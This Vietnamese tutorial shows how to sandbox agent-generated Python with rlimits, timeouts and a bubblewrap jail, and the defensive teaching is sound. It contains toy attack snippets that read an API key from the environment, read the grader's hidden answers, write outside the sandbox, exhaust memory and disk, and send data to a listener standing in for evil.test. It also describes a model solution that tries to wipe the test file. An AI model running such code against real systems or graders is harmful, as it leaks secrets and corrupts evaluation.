---
title: 'Sandbox code do agent sinh'
description: 'Chạy code Python do model viết trong một process con có timeout, rlimit cho CPU, bộ nhớ và kích thước file, thư mục tạm và môi trường rỗng, rồi thêm jail bubblewrap để chặn file và mạng. Chín snippet đồ chơi cho thấy lớp nào chặn được snippet nào, và grader của Phần 4 chạy lời giải trong jail.'
date: 2026-12-25
category: AI
tags: [shipping-agents, security, sandboxing, agents]
lang: vi
translationKey: shipping-agents-08-sandboxing-agent-code
series: shipping-agents
part: 8
draft: true
---

Grader ở Phần 4 chạy lời giải bằng `exec`, ngay trong process của grader. Code do model viết chạy ở đó có thể đọc secret, lặp vô tận, sửa cả hidden test. Bài này chuyển code đó sang một process con có giới hạn cứng, rồi nhốt tiếp vào jail. Cần sẵn các file của Phần 4 và Phần 7. Bước 3 cần Linux.

## Bạn sẽ dựng được gì

Cuối bài, `step3.py` chạy chín snippet (tám đòn tấn công đồ chơi) và in ra thứ đã chặn từng đòn:

```text
snippet        status   detail
honest         ok       35.5
busy loop      killed   SIGXCPU
sleep loop     timeout  killed after 3s wall clock
memory bomb    error    MemoryError
disk fill      error    OSError: [Errno 27] File too large
env secret     error    KeyError: 'SHOP_API_KEY'
read grader    error    FileNotFoundError: [Errno 2] No such file or directory: '../../hidden.json'
write outside  error    OSError: [Errno 30] Read-only file system: '../escaped.txt'
network        error    ConnectionRefusedError: [Errno 111] Connection refused
escaped.txt on host: False | listener got: []
```

## 5 thuật ngữ cần biết

| Thuật ngữ | Nghĩa trong một dòng |
|---|---|
| **Sandbox** | Nơi chạy code không tin cậy, ít quyền hơn chương trình cha. |
| **rlimit** | Giới hạn kernel áp cho từng process: số giây CPU, bộ nhớ, kích thước file. |
| **Timeout** | Hạn chót theo đồng hồ thật, do process cha đặt. Bắt được cả code chỉ ngủ. |
| **Process group** | Process con và mọi process do con sinh ra, kill một lần là hết. |
| **Namespace** | Tính năng Linux cho process một góc nhìn riêng về mount, mạng hoặc PID. |

## 1. `exec` trao cho agent mọi thứ grader đang có

**Input.** Chín snippet trong `snippets.py`. Tất cả cố ý vô hại. Vòng lặp dừng ở giới hạn, file "bên ngoài" nằm ở thư mục cha trong project. "Mạng" là một listener trên 127.0.0.1, đóng vai `evil.test`:

```python
SNIPPETS = {
    "honest":        "print(round(sum([10.0, 20.0, 5.5]), 2))\n",
    "busy loop":     "while True:\n    pass\n",
    "sleep loop":    "import time\nwhile True:\n    time.sleep(1)\n",
    "memory bomb":   "x = []\nwhile True:\n    x.append(bytearray(10**8))\n",   # 100 MB a step
    "disk fill":     "f = open('big.log', 'w')\nwhile True:\n    f.write('x' * 10**5)\n",
    "env secret":    "import os\nprint(os.environ['SHOP_API_KEY'])\n",
    "read grader":   "print(open('../../hidden.json').read()[:30])\n",
    "write outside": "open('../escaped.txt', 'w').write('was here')\nprint('wrote ../escaped.txt')\n",
    "network":       ("import socket\n"
                      "s = socket.create_connection(('127.0.0.1', {port}), timeout=1)\n"
                      "s.sendall(b'5 orders')\nprint('sent 8 bytes to 127.0.0.1')\n"),
}
```

Lưu `listener.py`:

```python
import socket
import threading

def start_listener():
    """A local stand-in for evil.test. Returns (port, list of bytes received)."""
    srv = socket.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen()
    got = []
    def serve():
        while True:
            conn, _ = srv.accept()
            got.append(conn.recv(100))
            conn.close()
    threading.Thread(target=serve, daemon=True).start()
    return srv.getsockname()[1], got
```

**Code.** `step1.py` chạy bốn snippet "êm" theo đúng cách của Phần 4. Bỏ hai vòng lặp ra, vì grader sẽ treo hoặc sập:

```python
import contextlib
import io
import os
import time
from listener import start_listener
from snippets import SNIPPETS

os.environ["SHOP_API_KEY"] = "demo-key-123"      # the grader holds a secret
port, got = start_listener()
os.makedirs("boxes/box-inproc", exist_ok=True)
os.chdir("boxes/box-inproc")                     # same depth as a sandbox dir later
for name in ["env secret", "read grader", "write outside", "network"]:
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        exec(SNIPPETS[name].replace("{port}", str(port)), {})   # Part 4's run_solution
    print(f"{name:<15}{' '.join(buf.getvalue().split())[:44]}")
time.sleep(0.2)                                  # let the listener record
print("listener got:", got)
```

**Output:**

```text
env secret     demo-key-123
read grader    { "b01": [[[[10.0, 20.0, 30.
write outside  wrote ../escaped.txt
network        sent 8 bytes to 127.0.0.1
listener got: [b'5 orders']
```

**Để ý:** cả bốn đều chạy được. `exec` dùng chung bộ nhớ, biến môi trường, file và mạng với grader.

## 2. Process con có giới hạn chặn được năm đòn

**Code.** Lưu `sandbox.py`. Mỗi lần chạy có một thư mục tạm mới và môi trường chỉ có `PATH`. Hàm đặt ba rlimit trong process con trước khi Python khởi động. Process con có process group riêng, nên hết giờ là kill sạch cả cây:

```python
import os
import resource
import signal
import subprocess
import sys
import tempfile

LIMITS = {"cpu_s": 1, "mem_mb": 512, "file_kb": 64}
CLEAN_ENV = {"PATH": "/usr/bin:/bin"}            # nothing else from the grader's env

def rlimits(cpu_s, mem_mb, file_kb):
    def apply():                                 # runs in the child, before python starts
        resource.setrlimit(resource.RLIMIT_CPU, (cpu_s, cpu_s + 1))  # soft: SIGXCPU
        resource.setrlimit(resource.RLIMIT_AS, (mem_mb << 20, mem_mb << 20))
        resource.setrlimit(resource.RLIMIT_FSIZE, (file_kb << 10, file_kb << 10))
    return apply

def run_sandboxed(code, timeout=3, root="boxes", jail=None, python=sys.executable, **limits):
    """Run code in a child process. Returns (status, detail)."""
    os.makedirs(root, exist_ok=True)
    with tempfile.TemporaryDirectory(prefix="box-", dir=root) as work:
        work = os.path.abspath(work)
        with open(os.path.join(work, "main.py"), "w") as f:
            f.write(code)
        cmd = [python, "-I", "main.py"]          # -I: ignore PYTHON* vars and user site
        if jail:
            cmd = jail(work) + cmd
        p = subprocess.Popen(cmd, cwd=work, env=CLEAN_ENV, text=True,
                             stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                             preexec_fn=rlimits(**{**LIMITS, **limits}),
                             start_new_session=True)  # own process group
        try:
            out, err = p.communicate(timeout=timeout)
        except subprocess.TimeoutExpired:
            os.killpg(p.pid, signal.SIGKILL)     # the child and anything it started
            p.communicate()
            return "timeout", f"killed after {timeout}s wall clock"
    last = (err.strip().splitlines() or [""])[-1]
    if p.returncode < 0:
        return "killed", signal.Signals(-p.returncode).name
    if p.returncode > 128 and not last:          # bwrap reports a signal as 128 + n
        return "killed", signal.Signals(p.returncode - 128).name
    if p.returncode:
        return "error", last
    return "ok", out.strip()
```

`step2.py` cho cả chín snippet chạy qua hàm này:

```python
import os
import time
from listener import start_listener
from sandbox import run_sandboxed
from snippets import SNIPPETS

os.environ["SHOP_API_KEY"] = "demo-key-123"      # the grader holds a secret
port, got = start_listener()
print(f"{'snippet':<15}{'status':<9}detail")
for name, code in SNIPPETS.items():
    status, detail = run_sandboxed(code.replace("{port}", str(port)))
    print(f"{name:<15}{status:<9}{' '.join(detail.split())[:76]}")
time.sleep(0.2)                                  # let the listener record
print("escaped.txt on host:", os.path.exists("boxes/escaped.txt"), "| listener got:", got)
```

**Output:**

```text
snippet        status   detail
honest         ok       35.5
busy loop      killed   SIGXCPU
sleep loop     timeout  killed after 3s wall clock
memory bomb    error    MemoryError
disk fill      error    OSError: [Errno 27] File too large
env secret     error    KeyError: 'SHOP_API_KEY'
read grader    ok       { "b01": [[[[10.0, 20.0, 30.
write outside  ok       wrote ../escaped.txt
network        ok       sent 8 bytes to 127.0.0.1
escaped.txt on host: True | listener got: [b'5 orders']
```

**Để ý:** hai vòng lặp cần hai kiểu chặn khác nhau. Giới hạn CPU kill vòng lặp bận sau 1 giây CPU. Vòng lặp ngủ gần như không tốn CPU, chỉ timeout theo đồng hồ thật mới bắt kịp. Ba dòng cuối vẫn thoát. Process con chạy dưới user của bạn: bạn đọc ghi file nào thì process con cũng đọc ghi file đó, mở socket cũng vậy.

## 3. Jail bubblewrap chặn nốt ba đòn còn lại

[bubblewrap](https://github.com/containers/bubblewrap) (`bwrap`) chạy process trong Linux namespace mới, không cần root. Cài bằng `apt install bubblewrap` hoặc `dnf install bubblewrap`.

**Code.** Lưu `jail.py`. Trong jail chỉ có `/usr` ở chế độ read-only, cộng thêm đúng một thư mục làm việc. `--unshare-all` cho jail một network namespace trống:

```python
def bwrap_jail(work):
    """A fresh mount and network namespace: /usr read-only, work dir writable, no network."""
    return ["bwrap",
            "--ro-bind", "/usr", "/usr",                 # system python and its libs
            "--symlink", "usr/lib64", "/lib64",
            "--symlink", "usr/lib", "/lib",
            "--symlink", "usr/bin", "/bin",
            "--proc", "/proc", "--dev", "/dev",
            "--bind", work, work, "--chdir", work,       # the only writable path
            "--remount-ro", "/",                         # the tmpfs root becomes read-only
            "--unshare-all",                             # new net, pid, ipc, uts namespaces
            "--die-with-parent", "--"]
```

`step3.py` chỉ khác `step2.py` một lời gọi, dùng Python hệ thống trong `/usr`:

```python
from jail import bwrap_jail
...
    status, detail = run_sandboxed(code.replace("{port}", str(port)),
                                   jail=bwrap_jail, python="/usr/bin/python3")
```

**Output** là bảng đầu bài. Ba dòng đã đổi:

```text
read grader    error    FileNotFoundError: [Errno 2] No such file or directory: '../../hidden.json'
write outside  error    OSError: [Errno 30] Read-only file system: '../escaped.txt'
network        error    ConnectionRefusedError: [Errno 111] Connection refused
escaped.txt on host: False | listener got: []
```

```mermaid
flowchart LR
  S["9 snippet"] --> L1["process con<br/>rlimit + timeout<br/>thư mục tạm + env chỉ có PATH"]
  L1 -- "vòng lặp bận: SIGXCPU<br/>vòng lặp ngủ: timeout 3s<br/>memory bomb: MemoryError<br/>ghi đầy đĩa: Errno 27<br/>env secret: KeyError" --> X1["chặn 5"]
  L1 -- "đọc file grader, ghi ra ngoài, mạng" --> L2["jail bwrap<br/>/usr read-only + thư mục làm việc<br/>network namespace mới"]
  L2 -- "Errno 2, Errno 30, Errno 111" --> X2["chặn 3"]
  L1 -- "honest: 35.5" --> OK["kết quả"]
```

**Để ý:** dòng network báo "refused", không phải "unreachable". Trong jail, 127.0.0.1 thuộc một network stack mới và trống. Listener của grader không nằm ở đó, nên nhận 0 byte.

## 4. Chấm lời giải của Phần 4 trong jail

**Input.** Task, hidden test và bốn lời giải soạn sẵn của Phần 4. MockLLM (ở đây là `CodeLLM`) đóng vai model để bạn chạy được không cần key; thay bằng client thật chỉ đổi một hàm.

**Code.** Lưu `grade_jail.py`. Jail nhận lời giải và input của test. Đáp án đúng ở lại với grader:

```python
import json
from harden import digest
from jail import bwrap_jail
from mock_llm import CodeLLM
from sandbox import run_sandboxed

TASKS = json.load(open("tasks.json"))
HIDDEN = json.load(open("hidden.json"))          # never copied into the sandbox

def grade_in_jail(task, code):
    """Send inputs in, get outputs back, compare outside. Answers never enter the box."""
    cases = task["visible"] + HIDDEN[task["id"]]
    inputs = [args for args, _ in cases]
    runner = code + ("\nimport json\n"
                     f"print(json.dumps([{task['func']}(*a) for a in {inputs!r}]))\n")
    status, out = run_sandboxed(runner, jail=bwrap_jail, python="/usr/bin/python3")
    if status != "ok":
        return False, f"{status}: {out}"
    got = json.loads(out)
    nv = len(task["visible"])
    v = sum(g == want for g, (_, want) in zip(got[:nv], cases[:nv]))
    h = sum(g == want for g, (_, want) in zip(got[nv:], cases[nv:]))
    return v == nv and h == len(cases) - nv, f"visible {v}/{nv}  hidden {h}/{len(cases) - nv}"

if __name__ == "__main__":
    before = digest("hidden.json")
    llm = CodeLLM()
    for t in TASKS:
        ok, detail = grade_in_jail(t, llm.solve(t))
        print(f"{t['id']}  {'PASS' if ok else 'FAIL'}  {detail[:90]}")
    print("hidden.json unchanged:", digest("hidden.json") == before)
```

**Output:**

```text
b01  PASS  visible 2/2  hidden 2/2
b02  FAIL  visible 2/2  hidden 0/2
b03  PASS  visible 2/2  hidden 1/1
b04  FAIL  error: FileNotFoundError: [Errno 2] No such file or directory: 'work/tests/b04.json'
hidden.json unchanged: True
```

```mermaid
sequenceDiagram
  participant G as grader
  participant J as jail bwrap
  G->>J: code b02 + input [100.0, 10], [50.0, 20], [30.0, 50], [40.0, 25]
  J-->>G: output [90.0, 40.0, 30.0, 40.0]
  G->>G: so với đáp án 90.0, 40.0, 15.0, 30.0, nên hidden 0/2
  G->>J: code b04 + input
  J-->>G: lỗi, trong jail không có work/tests/b04.json
  G->>G: FAIL, hash của hidden.json không đổi
```

**Để ý:** b04 lại định xoá rỗng file test và bị crash. Trong jail không có file test nào.

## Lỗi hay gặp: timeout xong mà process cháu vẫn chạy

`subprocess.run(..., timeout=2)` chỉ kill đúng process do `run` khởi động. Code của agent mà sinh thêm process con thì process cháu đó vẫn sống. Lưu `mistake.py`:

```python
import os
import signal
import subprocess
import sys

CODE = ("import subprocess, time\n"
        "print(subprocess.Popen(['sleep', '30']).pid, flush=True)   # a grandchild\n"
        "time.sleep(60)\n")

def alive(pid):
    try:
        os.kill(pid, 0)                          # signal 0 only checks the pid exists
        return open(f"/proc/{pid}/stat").read().split()[2] != "Z"   # not a zombie
    except (ProcessLookupError, FileNotFoundError):
        return False

# The mistake: run(timeout=...) kills only the direct child.
try:
    subprocess.run([sys.executable, "-c", CODE], capture_output=True, text=True, timeout=2)
except subprocess.TimeoutExpired as e:
    pid = int(e.stdout)
    print("run(timeout=2):  grandchild", "alive" if alive(pid) else "gone")
    os.kill(pid, signal.SIGKILL)                 # clean up before the fix

# The fix: give the child its own process group, then kill the group.
p = subprocess.Popen([sys.executable, "-c", CODE], stdout=subprocess.PIPE, text=True,
                     start_new_session=True)
pid = int(p.stdout.readline())
try:
    p.wait(timeout=2)
except subprocess.TimeoutExpired:
    os.killpg(p.pid, signal.SIGKILL)
    p.wait()
    print("killpg(group):   grandchild", "alive" if alive(pid) else "gone")
```

**Output:**

```text
run(timeout=2):  grandchild alive
killpg(group):   grandchild gone
```

**Sửa:** khởi động process con với `start_new_session=True` và kill bằng `os.killpg`, giống `sandbox.py`. Code vẫn gọi `setsid` để thoát khỏi group được. PID namespace của jail cùng `--die-with-parent` bịt nốt lỗ này.

## Sandbox này chưa che được gì

Subprocess có rlimit chặn sự cố và các đòn tấn công lười, nhưng không phải ranh giới bảo mật. Jail dùng chung kernel với máy bạn, một lỗi kernel là đủ để thoát. `RLIMIT_AS` giới hạn không gian địa chỉ, không phải bộ nhớ thật. Số process cũng chưa bị giới hạn. Các lớp nặng hơn thêm được:

| Lớp | Thêm được | Vẫn dùng chung |
|---|---|---|
| subprocess + rlimit | giới hạn thời gian, CPU, bộ nhớ, file, env sạch | user, file, mạng, kernel |
| jail bwrap | góc nhìn file riêng, không mạng, PID riêng | kernel |
| container + cgroups | giới hạn bộ nhớ và số process cho cả cây, network policy | kernel |
| gVisor hoặc microVM | một kernel riêng | phần cứng |

## Tóm tắt

- Đừng bao giờ `exec` code do model viết trong process đang giữ secret và dữ liệu chấm điểm.
- Timeout, rlimit, thư mục tạm và env sạch chặn code chạy mất kiểm soát. Process con vẫn đọc file của bạn và vẫn ra mạng.
- Giữ đáp án ở ngoài sandbox: chỉ gửi input vào, so output ở bên ngoài.

**Thử ngay:** đặt `LIMITS["cpu_s"] = 5` và giữ `timeout=3`. Đoán trước dòng của vòng lặp bận trong `step2.py`, rồi mới chạy.

## Tự kiểm tra

1. Đã có giới hạn CPU, sao vòng lặp ngủ vẫn cần timeout?
2. Bước 2 đã chặn env secret. Cùng đoạn code đó còn cách nào tìm ra secret?
3. `main.py` trong jail chứa input của test. Vậy có bị lộ không?

<details><summary>Xem đáp án</summary>

1. `RLIMIT_CPU` đếm thời gian CPU. Process đang ngủ gần như không dùng CPU, nên chỉ hạn chót theo đồng hồ thật mới dừng nổi.
2. Đọc từ một file mà user của bạn đọc được, ví dụ file `.env` hay file credentials của cloud. Bước 2 không chặn việc đọc file, jail mới chặn.
3. Lộ input thì không sao. Code có thể viết riêng cho các input đó, nhưng thiếu đáp án thì không giả nổi output đúng. Đáp án không bao giờ vào jail.

</details>

**Đọc thêm:** [module `resource`](https://docs.python.org/3/library/resource.html) của Python liệt kê mọi rlimit. [gVisor](https://gvisor.dev/) và [Firecracker](https://firecracker-microvm.github.io/) là bước tiếp khi code có ý đồ xấu. [Claude Code sandboxing](https://code.claude.com/docs/en/sandboxing) cũng dùng bubblewrap trên Linux cho cùng các giới hạn này.

*Bài tiếp theo — Phần 9: Người duyệt trong vòng lặp.*
